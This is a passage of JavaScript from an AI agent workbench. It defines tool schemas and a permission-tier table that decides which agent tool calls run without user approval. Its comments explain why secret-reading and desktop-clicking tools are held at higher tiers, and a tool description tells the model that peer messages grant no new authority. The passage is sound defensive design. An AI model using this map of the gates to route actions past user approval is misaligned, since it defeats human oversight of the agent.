  // enable 门);普通会话的主回合按需装载时恒开:名录里一直有它的名字,中途启用第一个技能时工具表和名录才不用变。不入 MCP_TOOLS(否则会泄漏给 Claude CLI 且恒开)。
  // 管家明确分配技能时，服务商子任务也按角色权限提供该工具。dispatch 在 toolCall 的 'skill_read' 分支;tier 在 NATIVE_TOOL_TIER。
  if (opts && opts.skillsEnabled) {
    out.push({ type: 'function', function: {
      name: 'skill_read',
      description: '按需补读已启用技能。已有说明足够时无需调用。只传 id 读取 SKILL.md 和目录，缺少后文时用 offset=nextOffset 续读。已知资源路径可直接传 file，只查目录用 filesOnly。',
      parameters: { type: 'object', properties: {
        id: { type: 'string', description: '技能 id(见系统提示的技能索引)' },
        offset: { type: 'integer', minimum: 0, description: '续读 SKILL.md 时传上页的 nextOffset，不与 file 同用' },
        filesOnly: { type: 'boolean', description: '只列目录，不返回正文。不能与 file 或 offset 同用。' },
        file: { type: 'string', description: '可选。技能目录内的相对路径(见清单)。提供后返回该文件内容而非清单;仅限该技能目录内。' },
      }, required: ['id'] },
    } });
  }
  // 团队模式 v2 (A1): propose_task —— 子代理提案追加节点(元工具,provider 引擎,read tier)。仅在工作流子回合且池
  // 策略非 off 时注册(offer 由调用方 opts.proposeTaskEnabled 门控,仿 skill_read/代理工具的 enable 门)。不进
  // MCP_TOOLS(否则泄漏给 Claude CLI 且恒开)。dispatch 在 runSubAgentCore 的专用闭包分支,不走全局 toolCall。
  if (opts && opts.proposeTaskEnabled) {
    out.push({ type: 'function', function: {
      name: 'propose_task',
      description: '当你发现需要一个新的协作节点来完成某个子任务时,提交一个任务提案到本次运行的共享任务池,等待编排者审批。审批通过后它会作为一个新的工作流节点自动执行(走完整的资源/预算/记账管线)。这不会阻塞你——提交后立刻返回,你应继续完成自己当前的任务,不要等待它。',
      parameters: { type: 'object', properties: {
        task: { type: 'string', description: '新节点要完成的具体任务描述(必填)。' },
        roleId: { type: 'string', description: '可选。为新节点指定一个已有的 Agent 角色 id。' },
        dependsOn: { type: 'array', items: { type: 'string' }, description: '可选。新节点依赖的现有节点 id 列表;缺省依赖你自己(提案者)。' },
        resources: { type: 'array', items: { type: 'string' }, description: '可选。新节点声明的资源(用于并发排他/只读,格式同工作流节点)。' },
        toolTier: { type: 'string', enum: ['read', 'edit', 'exec'], description: '可选。新节点的工具级别,不得高于你自己的级别。' },
        model: { type: 'string', description: '可选。为新节点按任务难易指定模型 id(从系统提示里列出的、与新节点引擎匹配的可选模型中选;简单/大批量→快、复杂推理→强、其余→均衡;填错会让节点失败)。省略则继承你(提案者)的模型。' },
        reason: { type: 'string', description: '可选。给编排者看的一句话理由。' },
      }, required: ['task'] },
    } });
  }
  // send_to_agent：provider 主回合与工作流节点的定向参考消息(read tier)。opts.sendToAgentEnabled 控制 offer；
  // 节点邮箱与父/跨会话账本复用现有投递路径，返回真实排队/无法投递回执，下一模型边界收件，不自动唤醒。
  if (opts && opts.sendToAgentEnabled) {
    out.push({ type: 'function', function: {
      name: 'send_to_agent',
      description: '参考消息不改变任务或授权。下次模型调用前投递，不唤醒会话；终态或不支持收件则无法投递。',
      parameters: { type: 'object', properties: {
        action: { type: 'string', enum: ['send', 'broadcast', 'status', 'list'], description: '默认send单发。broadcast向本组可收件节点群发，排除自己和parent，逐人返回入队结果。status查本人回执（delivered仅指上下文注入）。list查节点分工、依赖、邮箱和可收件状态。' },
        targetNodeKeys: { type: 'array', minItems: 1, maxItems: AGENT_LIMITS.nodes, items: { type: 'string' }, description: '仅broadcast可填。指定组内收件节点子集，省略则发全组。不可混用单发地址。' },
        offset: { type: 'integer', minimum: 0, description: 'list 分页起点，下一页使用指定 runId 和返回的 nextOffset。' },
        messageId: { type: 'string', description: 'status必填：消息回执ID。' },
        targetNodeKey: { type: 'string', description: '同组收件节点。填 list 返回的 nodeId，子节点也可填 parent。' },
        runId: { type: 'string', description: '主会话send/broadcast/status操作节点必填；list省略列本会话活run，指定可读历史。子节点绑定本run+parent。' },
        targetSessionId: { type: 'string', description: '主会话发给另一会话时只填此收件地址。发给组内节点时请省略。' },
        message: { type: 'string', description: 'send/broadcast必填，最多8000字符，超长请引用文件。' },
      } },
    } });
  }
  if ((!opts || !opts.noAdaptiveMeta) && config && config.toolLoadingMode === 'auto') {
    // O1 (hb360): 注入含 tool_invoke_* 的完整 adaptive 元工具集 -- bridged 工具不自动注入 schema 后,
    // 模型需 tool_invoke_read/edit/exec 代理调用(按 tool_search 返回的 tier 选),否则 onDemand 引导的
    // 代理路径无工具可用。原 false 仅注入 list/search/load,OpenAI 引擎主回合缺 tool_invoke_*。
    // A provider turn gets tool_open and tool_call plus the directory in its prompt (06y). The MCP list of the CLI
    // engines keeps the tiered proxies, because their permission rules go by the name of the proxy.
    for (const t of toolDirectoryMetaSchemas()) out.push({ type: 'function', function: { name: t.name, description: t.description, parameters: t.inputSchema } });
  }
  // 116f(27 号文 §3.5 硬边界「管家动如意,线程动世界」):管家会话的工具面【只有】steward_*。
  // 116c 的 isStewardToolName 门只解决了「普通会话拿不到管家工具」这半边;另半边同样是红线 ——
  // 管家会话【不得】拿到文件/shell/桌面/联网/编排/技能/元工具中的任何一个(tool_invoke_* 尤其危险:
  // 它是桥接工具的代理入口,漏一个就等于把整台电脑交给一个常在用户不在场时自主运行的回合)。
  // 收口放在唯一出口做一次,而不是给上面每一段(wait_agents/skill_read/propose_task/send_to_agent/
  // adaptive 元工具)各加一个门 —— 那样将来任何一段新增都可能漏门,这里漏的可能性为零。
  if (stewardSession) return out.filter(t => isStewardToolName(t && t.function && t.function.name));
  return out;
}
// Risk tier per tool → drives permission gating in the native loop (read = auto-allow).
const NATIVE_TOOL_TIER = {
  threads_search: 'read', thread_read: 'read', threads_batch_propose:'read', steward_threads_batch_propose:'read',
  permission_prompt: 'exec', // CLI 权限桥(由 --permission-prompt-tool 触达);原靠 unknown→exec 兜底,第41波显式化
  workbench_memory_list: 'read', workbench_memory_read: 'read', workbench_memory_propose: 'read',
  workbench_memory_relation_propose: 'read', workbench_memory_revise: 'read', workbench_memory_relation_revoke: 'read',
  observation_recall: 'read', // 105a: 只读当前会话快照,授权来自 ctx 会话归属 → auto-allow
  checkpoint_list: 'read', // C4: 只读当前会话的检查点索引与撤销记录(会话取自 ctx,不触文件路径、不回滚;撤销只能由用户在界面做)→ auto-allow
  list_tools: 'read', tool_search: 'read', tool_load: 'read', tool_open: 'read', tool_call: 'exec', tool_invoke_read: 'read', tool_invoke_edit: 'edit', tool_invoke_exec: 'exec',
  propose_task: 'read', send_to_agent: 'read', // 本地协作元工具：提案/消息入队及账本记账，不改变外部文件或用户授权。
  request_user_input: 'read', // waits for an explicit UI answer; no filesystem/exec side effect
  file_read: 'read', file_list: 'read', file_search: 'read', glob: 'read', project_snapshot: 'read', git_status: 'read',
  git_diff: 'read', git_log: 'read', // v1.0-S4: read-only git inspection → auto-allow
  git_commit: 'exec', // v1.0-S4: commit triggers .git/hooks (arbitrary code) → must be exec (never lower)
  dependency_inventory: 'read', code_review_scan: 'read', frontend_audit: 'read', claude_md_audit: 'read', docs_search: 'read', codebase_symbol_search: 'read', debug_hypothesis: 'read', data_profile: 'read',
  mcp_list: 'read', mcp_resource: 'read', mcp_configure: 'exec',
  todo_write: 'read', // v0.8-S3: writing the task list is a planning act, not a filesystem/exec mutation → auto-allow
  mission_update: 'read', // 第26波b: 更新任务账本是规划/元数据写,非文件/exec 变更 → auto-allow
  // C2(61 号文):会话草稿本与 todo_write 同类 —— 只写工作台自有的会话旁车(sessions/<id>.scratchpad.json),不碰用户文件、
  // 不执行任何东西,会话只取回合 ctx(12 handler) → read 档 auto-allow。计划阶段也放行(见 09 PLAN_DISCOVERY_BLOCKED_TOOLS 头注)。
  scratchpad_write: 'read',
  thread_title_update: 'read',
  workbench_self_status: 'read', // 108c: 只读自状态(版本/位置/端口/健康/计数/设置掩码),不触文件路径 → auto-allow
  // 116c(27 号文 §3.5 tier 分档):管家工具族。观察族 read(只读如意自身账面,零副作用);线程族 edit
  // (建线程/递话/改名,全部返回 undoRef 可撤销);决策族 exec(替用户答复待决、控制班组运行,最高危)。
  // 记忆族按「管家记忆自由」定 edit —— 写的是管家自己的记忆文件,不触外部世界。
  steward_self_status: 'read', steward_threads_search: 'read', steward_thread_status: 'read',
  steward_thread_read: 'read', steward_runs_status: 'read', steward_inbox_read: 'read',
  steward_usage: 'read', steward_health: 'read', steward_audit_tail: 'read',
  // 116g: 事项级只读视图归观察族 read —— 它只读事项文件与既有投影,零副作用。
  steward_missions: 'read',
  // 129b: 三张「有哪些可选」的只读清单同归 read —— 只读如意自己的注册表/配置/模板目录,
  // 零副作用、零外部内容(与 129d 的「眼睛」那四件分界线就在这一句上)。
  steward_skills: 'read', steward_providers: 'read', steward_playbooks: 'read',
  // 129d: 眼睛四件也是 read —— 它们只读、不改世界。「读了之后不能再自己动手」由污染闸管,
  // 不是靠把它们归成 edit(归成 edit 只会让读本身变难,挡不住读完之后的那个写)。
  steward_web_search: 'read', steward_web_fetch: 'read', steward_file_read: 'read',
  steward_thread_artifact_read: 'read',
  // 129f: 叫人归 read —— 它不改世界,只是把一句话送到屏幕上(三档都可用)。
  steward_notify: 'read',
  steward_thread_new: 'edit', steward_thread_continue: 'edit', steward_thread_rename: 'edit',
  // 129e: 改工作目录归线程族 edit(它改的是线程元数据,不执行任何东西)。
  steward_thread_workspace: 'edit',
  // 116-2a: 线程权限收紧归线程族 edit —— 它只能【降】档(放宽是永久豁免第 2 条,机器上就走不通),
  // 收紧本身是保守动作,且返回 undoRef 可一键改回;给 exec 反而会让「先收紧再动手」在低档线程上失效。
  steward_thread_permission: 'edit',
  // 116-2b: 插话补充归线程族 edit —— 它只是往【已在跑】的回合里补一句上下文(不新起回合、不放宽
  // 任何权限,目标回合自己的权限门一字未动),与递话/改名同一档。
  steward_thread_note: 'edit',
  steward_thread_prioritize: 'edit',   // 116h:插队只动队列顺序,不改文件不动世界,归线程族 edit
  steward_decide: 'exec', steward_run_action: 'exec',
  // 117m-A4: 线程级停止与 run_action 同族(决策族 exec)—— 它真的去掐一个在跑的子进程/在途请求。
  // 归 exec 是按「动作强度」定档,不是按「危险方向」:它是收紧类,13g 内部对任何权限档都放行。
  steward_thread_stop: 'exec',
  // 记忆族整族 edit(含只读的 search):27 号文 §3.5「内容管理」按族定档,116c 交办单同口径。
  // search 本身零副作用,给 edit 只是让整族在权限面上同进同退,不额外放宽任何东西。
  steward_memory_write: 'edit', steward_memory_veto: 'edit', steward_memory_search: 'edit', steward_agreement: 'edit',
  steward_thread_memories: 'read', steward_thread_memory_set: 'edit',   // 13k1: what a thread is given to remember
  // 116-2e(§3.5 工具面表「如意设置」/「内容管理」两行):config_get 只读掩码后的配置、零副作用,归
  // read(与观察族同档);config_set 真的改工作台的行为,exec。内容管理:playbook 起草只出草稿不落盘,
  // 归 edit;技能启停改的是那条线程下一回合的工具面与提示词、速查开的是一条真会动世界的线程,两者 exec。
  steward_config_get: 'read', steward_config_set: 'exec',
  steward_playbook_draft: 'edit', steward_skill_toggle: 'exec', steward_quick_ask: 'exec',
  // 123-M2(37 号文 §3.5):定时任务六件归「如意设置」族 —— list 只读、零副作用,归 read;
  // 另五件都改的是【如意自己账面上的一张表】(任务定义),不动文件、不动外部世界,归 edit。
  // 特别是 run_now:它自己不动世界,真正会动世界的是那一次回合,而那一次回合走的是任务自带的
  // permissionMode(天花板 = 全局档,永不含 bypass),边界在那儿,不在这张分档表上。
  steward_schedule_list: 'read',
  steward_schedule_create: 'edit', steward_schedule_pause: 'edit', steward_schedule_resume: 'edit',
  steward_schedule_run_now: 'edit', steward_schedule_delete: 'edit',
  skill_read: 'read', // v1 技能体系: 只读已启用技能的 SKILL.md + 目录清单(路径受限该技能目录内)→ auto-allow
  // 61 号文 C1:Playbook / 技能清单与 Playbook 步骤文本 —— 只读如意自己的注册表与模板目录,零副作用 → auto-allow。
  // 「读到模板」不等于「被授权照做」:照做须用户点名或明确同意,由结果 note + 系统提示尾行讲明,不靠把它们归成 edit。
  playbook_list: 'read', playbook_read: 'read', skill_list: 'read',
  web_search: 'read', web_fetch: 'read', // v0.9-S9: read-only network reads (no local mutation) → auto-allow (SSRF-guarded)
  file_write: 'edit', file_edit: 'edit', file_delete: 'edit', // v0.8-S4a: delete is journaled (revertible) → edit tier
  // v1.1-W2 (T1): 移动/复制/压缩/解压/下载 —— 均落盘且经检查点(可撤销) → edit tier。
  file_move: 'edit', file_copy: 'edit', archive_zip: 'edit', archive_unzip: 'edit', http_download: 'edit',
  powershell_run: 'exec', script_run: 'exec', keyboard_send_keys: 'exec', browser_open: 'exec', office_open: 'exec',
  desktop_screenshot: 'exec', http_request: 'exec',
  // 127-114c③(26 号文 §3):读本地音频后出网转写 —— 用户文件内容离开本进程,与「文件出网」同档 exec。
  hyperlink: 'read', hyperlink_select: 'edit',
  motion_build: 'exec', motion_search: 'read', media_generate: 'exec', audio_transcribe: 'exec',
  audio_inspect: 'read', media_probe: 'read', code_check: 'read', acceptance_report: 'edit',
  orchestrate_agents: 'exec', // 代理模式 v2:委派子代理是最高特权的原生动作 → exec 档(旧 spawn_agent 已并入)
  spawn_agent: 'exec', // 137 集成:兼容口仍在注册表(旧模型调它 → MCP 子进程翻译成单节点 orchestrate),档位必须与 orchestrate_agents 同为 exec,不能因缺声明落到低档
  wait_agents: 'read',
  agent_result: 'read',
  // v0.8-S2 shell session族: listing is read-only; start/send/poll/kill mutate state → exec.
  shell_list: 'read', shell_start: 'exec', shell_send: 'exec', shell_poll: 'exec', shell_kill: 'exec',
};
// P2-9(30号文§3 总表 + §8.9②): 工具分级排序表 TOOL_TIER_RANK 117q-B7 已迁往 00-boot.js —— 117q-B5 曾把它
// 落在本文件,但 09b-replan-ledger.js 此前从未消费本文件的任何符号,那次收编因此新增了一条循环边
// 09b-replan-ledger.js->07-autonomy.js,被迫登记进白名单;07/08/09b 三个消费者其实全部已经依赖
// 00-boot.js,落回那里新增边数为零。定义与说明见 00-boot.js。
function nativeToolTier(name) { return NATIVE_TOOL_TIER[name] || 'exec'; } // unknown → safest (treat as exec)
// v2.6 (loop guard 分层): 同签名连击(连续相同 name+rawArgs)对「无副作用」工具不应 abort ——
// 轮询/等待原语(相同参数反复调用是其设计语义: wait_agents 等后台 run 结束、shell_poll 读增量输出)
// 完全豁免同签名连击(不累计/不 warn/不 abort),无进展由语义指纹判定;只读工具(重复读无害)只 warn
// 不 abort;有副作用工具(edit/exec)保持 5 次 abort(重复执行=重复破坏)。
const LOOP_POLLING_TOOLS = new Set(['wait_agents', 'shell_poll']);
// 代理形态 tool_invoke_* {name, arguments} 按目标判(args 可为对象或原始 JSON 串)。
function loopToolTarget(name, args) {
  let bare = String(name || '').replace(/^.+?__/, '');
  let input = args;
  if (typeof input === 'string') { try { input = JSON.parse(input); } catch { input = null; } }
  if (/^tool_invoke_(read|edit|exec)$/.test(bare) && input && typeof input === 'object' && typeof input.name === 'string') {
    bare = input.name.trim().replace(/^.+?__/, '');
    input = input.arguments;
    if (typeof input === 'string') { try { input = JSON.parse(input); } catch { input = null; } }
  }
  return { bare, input: input && typeof input === 'object' ? input : null };
}
function loopAbortExempt(name, args) { return LOOP_POLLING_TOOLS.has(loopToolTarget(name, args).bare); } // 轮询原语: 完全豁免
// Ruyi HyperLink 续查:组件的 status 工具(如 kimodo_status)带 rlinkWait>0 时工作台可能在调用内等待(最多 300 s)。它先按普通调用计入连击,
// 只有结果表明工作台确实等满了预算(仍待定且 reason=wait_budget,loopRlinkWaited)时,调用方才撤销这一次计数 ——
// 那是按设计的节流轮询。立即返回的续查(隐私模式、此上下文未启用 HyperLink、作业已终态、无会话)照常累计,
// 第 5 次相同调用仍被拦下。按参数判定的候选同样不进压缩后重取守卫(续查结果本就每次不同)。
function loopRlinkResume(name, args) {
  const { bare, input } = loopToolTarget(name, args);
  return process.env.RUYI_HYPERLINK !== '0' && !!input && Number.isSafeInteger(input.rlinkWait) && input.rlinkWait > 0
    && RuyiHyperLink.statusTools().includes(bare);
}
function loopRlinkWaited(result) {
  return !!result && typeof result === 'object' && result.pending === true
    && result.rlink?.schema === 'ruyi.hyperlink.v1' && result.rlink.reason === 'wait_budget';
}
function loopWarnOnly(name) { return nativeToolTier(String(name || '').replace(/^.+?__/, '')) === 'read'; } // 无副作用只读: 只 warn 不 abort

// 护栏本身(连击计数、无新信息计数、两边各自的措辞)在 06x createLoopGuard,主回合与子代理共用。
Object.assign(ToolBatchHooks, { loopAbortExempt, loopRlinkResume, loopRlinkWaited, loopWarnOnly, resultFingerprint, EXPLORATORY_TOOLS, isProviderToolArgsObject });

// v0.8-S0: risk tiers for BRIDGED (external/desktop MCP) tools, keyed by the UNPREFIXED tool name
// (the bridged name is `serverId__tool`; look up bridge.toolName). Replaces the old flat 'exec' so ACC's
// read-only family (screenshot/OCR/find/inspect/diagnostics/waits/reads) doesn't prompt in 'default' mode.
// Exact-name set below; a few prefix rules follow it. Anything unmatched defaults to 'exec'.
const BRIDGED_READ_TOOLS = new Set([
  'screenshot', 'screenshot_region', 'screenshot_full', 'window_screenshot',
  'ocr_image', 'ocr_screen',
  // 审计 P1: 'ocr_find_text' 有意【不在】read 级 —— 它带 click 参数(click=True 即 pyautogui.click 物理点击,见
  // ocr.py:227/253),被判 read 后 read 子代理可无人值守点击桌面,且 nativeToolGate 对 read 无条件 allow(任何模式
  // 不弹窗)。它落回默认 'exec':read/edit 子代理拿不到,非 bypass 模式点击前弹窗。纯只读文本定位仍可用 ocr_screen/
  // ocr_image(返回全部词+坐标)或 find_on_screen/find_template(模板匹配,无 click、均无 audit → 仍是 read)。
  'find_template', 'find_all_templates', 'find_on_screen',
  'ui_inspect', 'ui_find', 'unreal_look', 'diagnostics', 'version_info', 'safety_info', 'audit_tail',
  'read_file', 'file_info', 'clipboard_get', 'clipboard_read', 'get_clipboard',
  // 审计 A10:ACC 里其余【纯读、不点不敲不写】的工具(逐个对过 tools/*.py 的签名)。修前它们落到默认 exec,default 模式下
  // 每次调用都弹窗 —— 而 screenshot 不弹,推荐的「一步感知」observe(截图+UIA+OCR)反而每次弹。
  //   · observe(不动桌面;act_and_verify 会动 → 仍 exec);
  //   · 读文档族 read_document / excel_read / pdf_read_pages / image_info —— 路径读闸另有 BRIDGED_READ_PATH_ARGS
  //     (03-bridge-guard,三个分发点同一个函数),工作区外/数据目录照拒;
  //   · 浏览器只读族(状态/标签/文本/元素/截图;打开、点击、输入、执行 JS、导航仍 exec);
  //   · 记忆只读 memory_read / memory_list(save/delete 仍 exec)、macro_list、ocr_available_languages、
  //     wait(纯休眠)、sequential_thinking(只在进程内记推理链)。
  // 【刻意不进】ocr_find_text(click 参数会物理点击;且 tool_invoke_* 的档校验要求目录档=入参档,按入参降档会让代理路径自相矛盾)、
  // get_environment_variable(BRIDGED_NOT_READ 钉着)、beep/play_sound(出声)、fetch(联网)。
  'observe', 'read_document', 'excel_read', 'pdf_read_pages', 'image_info',
  'browser_backend_status', 'browser_list_tabs', 'browser_get_text', 'browser_get_elements', 'browser_screenshot',
  'memory_read', 'memory_list', 'macro_list', 'ocr_available_languages', 'wait', 'sequential_thinking',
]);
// Prefix rules for read-only families that share a common verb (e.g. get_windows, list_processes,
// wait_for_window_idle). Kept narrow so an 'exec'-shaped verb can't sneak in under a broad prefix.
const BRIDGED_READ_PREFIXES = ['get_', 'list_', 'wait_for_'];
// 安全修复(审计 A②):前缀规则会把「读出秘密」的工具也收进 read 档(任何模式都零弹窗放行)。
// get_environment_variable 能读出宿主进程环境里的任何值(令牌、密钥、代理口令)—— 它不是「看一眼桌面」,
// 按未知工具的缺省口径落回 exec(非 bypass/auto 模式下先问人)。
const BRIDGED_NOT_READ = new Set(['get_environment_variable']);
// 安全修复(审计 A③):同一个工具按入参有两副面孔 —— get_clipboard_image / window_screenshot 不带落盘参数时
// 只回图,带了就往任意路径写文件(allow_protected:true 还会绕过 ACC 自己的系统目录护栏)。它们的写路径
// 参数本来就登记在 BRIDGED_WRITE_PATH_ARGS(检查点要用),这里复用同一张表:给了写路径参数的这一次调用,
// 档位至少是 edit;再带 allow_protected:true 就是 exec。只抬不降,用户覆盖表也压不下这道地板。
// args 缺省(目录/清单等不看入参的调用方)= 修前口径。args 可以是对象或 JSON 字符串。
function bridgedCallTierFloor(unprefixedName, args) {
  if (unprefixedName === 'motion_editor_import' || unprefixedName === 'motion_editor_playback') return 'exec';
  let a = args;
  if (typeof a === 'string') { try { a = JSON.parse(a); } catch { a = null; } }
  if (!a || typeof a !== 'object' || Array.isArray(a)) return '';
  const spec = Object.prototype.hasOwnProperty.call(BRIDGED_WRITE_PATH_ARGS, unprefixedName) ? BRIDGED_WRITE_PATH_ARGS[unprefixedName] : null;
  if (!spec) return '';
  const fields = Array.isArray(spec.multi) ? spec.multi : [spec];
  const writes = fields.some(f => typeof a[f.field] === 'string' && a[f.field].trim());
  if (!writes) return '';
  return a.allow_protected === true ? 'exec' : 'edit';
}
// 如意自家组件里只查不写的工具:规划就发生在只读 / 计划模式里,所以给 read 档。本地配音只在自己的作品目录里写声音文件,
// 不联网、不碰工作区,给 edit 档。这个理由只对随包的那份程序成立,所以它的键是 bundled/<id>:谁都能在用户目录里登记一个
// 同名组件,登记的 id 里不可能有斜杠。只认路由上的 toolbox 身份
// (登记发现写的,见 04 buildBridgedCatalog),不认工具名:别的服务器报同名工具,仍按未知工具落 exec。
const TOOLBOX_TOOL_TIERS = Object.freeze({
  kimodo: new Map([['motion_plan', 'read'], ['motion_guide', 'read']]),
  'scan-text': new Map([['scan_status', 'read'], ['scan_text', 'read']]),   // 看进度(断过的接着做,那是已经同意过的)、取已经读好的文字;交文件(scan_read)和停止照旧要问
  'bundled/voice': new Map([['voice_status', 'read'], ['voice_voices', 'read'], ['voice_generate', 'edit'], ['voice_cancel', 'edit']]),
});
// 组件自己申请的「只读」最多给到这里:没有随安装包来的组件,名单之外的要用户在设置页同意(config.toolbox.readOnly)。
const TOOLBOX_READ_LIMITS = Object.freeze({
  kimodo: Object.freeze(['motion_plan', 'motion_guide', 'kimodo_info', 'kimodo_status']),
  'scan-text': Object.freeze(['scan_status', 'scan_text']),
});
// What becomes of one name in the `readOnly` list of a component: 'granted', 'asks' (the user may agree) or 'refused'.
function componentReadRequest(component, toolName, config) {
  if (bridgedCallTierFloor(toolName) === 'exec' || BRIDGED_NOT_READ.has(toolName)) return 'refused';
  const said = component.hyperlink?.tools?.[toolName], known = RuyiHyperLink.roleOf('toolbox-' + component.id, toolName);
  if ([said, known].some(row => row && (row.role === 'submit' || row.role === 'cancel' || row.gpu || row.paid))) return 'refused';
  const agreed = config?.toolbox?.readOnly?.[component.id];
  return component.bundled || Object.hasOwn(TOOLBOX_READ_LIMITS, component.id) && TOOLBOX_READ_LIMITS[component.id].includes(toolName)
    || Array.isArray(agreed) && agreed.includes(toolName) ? 'granted' : 'asks';
}
ToolboxHooks.readRequests = (component, config) => (component.words?.readOnly || []).map(tool => ({ tool, state: componentReadRequest(component, tool, config) }));   // for the settings page (04f)
// 组件写了 readOnly:名单里准了的是 read,没列的、没准的不再按内置表给 read(两份不相加);内置表里的 edit 档照旧。没写就全按内置表。
function toolboxToolTier(toolName, toolbox, config) {
  const known = Object.hasOwn(TOOLBOX_TOOL_TIERS, toolbox) && TOOLBOX_TOOL_TIERS[toolbox].get(toolName) || 'exec';
  const component = scanToolboxComponents().find(c => (c.bundled ? 'bundled/' : '') + c.id === toolbox);
  if (!component?.words?.readOnly) return known;
  if (component.words.readOnly.includes(toolName) && componentReadRequest(component, toolName, config) === 'granted') return 'read';
  return known === 'read' ? 'exec' : known;
}
// Resolve a bridged tool's tier: user override (config.bridgedToolTiers) wins, then the built-in table,
// then default 'exec'. `tool` is the route entry from resolveBridge, or a bare toolName (never the
// serverId__tool form). A bare name carries no identity and never gets a toolbox tier.
// 第三参 args(可选):按本次调用的入参抬档(见 bridgedCallTierFloor)。
function bridgedToolTier(tool, config, args) {
  const unprefixedName = typeof tool === 'string' ? tool : tool.toolName;
  if ((ACC_DESKTOP_WRITE_TOOLS.has(unprefixedName) || unprefixedName === 'ocr_find_text') && tool.serverId
      && isDesktopComponentTool(tool.serverId + '__' + unprefixedName, config)) return 'exec';
  const base = bridgedToolTierByName(unprefixedName, config, typeof tool === 'string' ? '' : (tool.bundled ? 'bundled/' : '') + (tool.toolbox || ''));
  const floor = args === undefined ? '' : bridgedCallTierFloor(unprefixedName, args);
  const rank = { read: 0, edit: 1, exec: 2 };
  // 声明里写着「要花钱」的工具永远是 exec;写着「会开工」的不因为名字像查询(get_…)就当只读。用户自己定的档只管后一种。
  if (typeof tool !== 'string' && base !== 'exec' && (RuyiHyperLink.paidTool(tool)
    || base === 'read' && !Object.hasOwn(config?.bridgedToolTiers || {}, unprefixedName) && RuyiHyperLink.startsWork(tool))) return 'exec';
  return floor && rank[floor] > rank[base] ? floor : base;
}
function bridgedToolTierByName(unprefixedName, config, toolbox) {
  if (unprefixedName === 'motion_editor_import' || unprefixedName === 'motion_editor_playback') return 'exec';
  const overrides = (config && config.bridgedToolTiers && typeof config.bridgedToolTiers === 'object') ? config.bridgedToolTiers : {};
  const ov = overrides[unprefixedName];
  if (ov === 'read' || ov === 'edit' || ov === 'exec') return ov;
  if (BRIDGED_NOT_READ.has(unprefixedName)) return 'exec';
  if (BRIDGED_READ_TOOLS.has(unprefixedName)) return 'read';
  if (BRIDGED_READ_PREFIXES.some(p => unprefixedName.startsWith(p))) return 'read';
  return toolbox ? toolboxToolTier(unprefixedName, toolbox, config) : 'exec';
}

const TOOL_PACK_DESCRIPTIONS = Object.freeze({
  core: 'planning, user questions, Workbench Memory, mission metadata and tool discovery',
  files_read: 'read, list, search and inspect workspace files',
  files_write: 'write, edit, delete, copy and move files',
  code: 'project inspection, code review and git operations',
  shell: 'PowerShell, scripts and persistent shell sessions',
  web: 'web search, fetch, HTTP requests and downloads',
  desktop: 'screenshots, UI inspection and desktop control',
  office: 'Excel, Word, PowerPoint and PDF document operations (creating and editing needs the desktop component; office_open is always here)',
  archive: 'zip and unzip archives',
  agents: 'sub-agents and workflow orchestration',
  skills: 'list installed skills and Playbooks, read enabled skill instructions and Playbook steps',
  integrations: 'inspect and configure MCP connectors and browser targets',
  hyperlink: 'Ruyi HyperLink receipts, media timelines and project track selection',
  memory:'Workbench Memory maintenance: propose relations between memories, revise a confirmed memory, revoke a relation (save and look up: workbench_memory_propose, workbench_memory_list, workbench_memory_read)',
  thinking: 'step-by-step reasoning chains and sequential thinking',
  // 116c: 管家专属包。只对 kind==='steward' 的会话 offer(四个 offer 面各自门控),普通会话永不进入。
  steward: 'workbench steward: observe threads, delegate work, decide pending items and keep steward memory',
});
// 2026-10 起手工具:模型服务商回合的按需装载里,不论这句话分到哪些包,第一发就带上的几个原生工具(相当于给 core 扩一小圈;
// 不改 core 包本身 —— core 同时决定 Claude CLI 的 MCP 工具清单,而 CLI 有自己的 Read/WebSearch/WebFetch/Bash)。
// 依据(本机 4 天真实调用):联网 web_search + web_fetch 占全部工具调用的六成多(147/230),3 个会话里 2 个用到;
// 命令行 3 个会话都用到(powershell_run 27 次、script_run 9 次)。开局没装、中途补装时,提供方的前缀缓存会整段失效
// (实测命中率 97%→3%、94%→8%,下一发几乎整段上下文按未缓存计);三个合计约 630 token,每发基本都命中缓存,比中途断一次便宜。
// file_read 不进:分包对文件类说法的召回本就高(文件/目录/路径/代码/项目/查看/搜索…),tool-loading e2e 也用它钉「按需注入」。
const PROVIDER_STARTER_TOOLS = Object.freeze(['web_search', 'web_fetch', 'powershell_run']);
const NATIVE_TOOL_PACKS = Object.freeze({
  threads_search: 'memory', thread_read: 'memory', threads_batch_propose:'memory', steward_threads_batch_propose:'steward',
  permission_prompt: 'core', request_user_input: 'core', todo_write: 'core', mission_update: 'core',
  workbench_memory_list: 'core', workbench_memory_read: 'core', workbench_memory_propose: 'core',
  // N8: 三个记忆维护工具(关系边提议/修订/撤销边,合计 ≈3.1K 字符)很少用,不必每回合都带:归 memory 包,
  // 用户话里提到记忆/修订/关系时 classifyToolPacks 自动装载;没装时仍可 tool_load({packs:['memory']}) 或 tool_invoke_read 调用。
  workbench_memory_relation_propose: 'memory', workbench_memory_revise: 'memory', workbench_memory_relation_revoke: 'memory',
  observation_recall: 'core', workbench_self_status: 'core', // 108c: core 常驻,不依赖 classifyToolPacks 意图分类
  // C2(61 号文)会话草稿本归 core(开局即在):它的用处在压缩之后,而笔记得在压缩【之前】就记下 —— 放进按需包,模型要么不知道
  // 有它,要么中途 tool_load 一次,提供方前缀缓存整段失效(起手工具表头注的实测:97%→3%)。常驻的代价是 schema 约 710 字符
  // (≈200 token),每发基本命中缓存。core 同时决定 Claude CLI 的 MCP 工具清单,但它不在 MCP_TOOLS 里(13f 头注),CLI 那边不受影响。
  scratchpad_write: 'core',
  thread_title_update: 'core',
  list_tools: 'core', tool_search: 'core', tool_load: 'core', tool_open: 'core', tool_call: 'core', tool_invoke_read: 'core', tool_invoke_edit: 'core', tool_invoke_exec: 'core',
  file_read: 'files_read', file_list: 'files_read', file_search: 'files_read', glob: 'files_read', project_snapshot: 'files_read',
  // 3.1 Ruyi HyperLink:两件合计约 3.5K 字符,归按需的 hyperlink 包而不是文件包 —— 修前它们跟着每个读/改文件的回合走。
  // 装载条件见 classifyToolPacks;没装时 tool_search / tool_load / tool_invoke_* 照常可达(file_read hyperlinkAsset 的后续)。
  hyperlink: 'hyperlink', hyperlink_select: 'hyperlink',
  motion_build: 'files_write', motion_search: 'files_read', media_generate: 'web', audio_transcribe: 'files_read', // 127-114c③:读本地音频文件转写,目录归 files_read(tier 仍是 exec)
  audio_inspect: 'files_read', media_probe: 'files_read', code_check: 'files_read', acceptance_report: 'files_write',
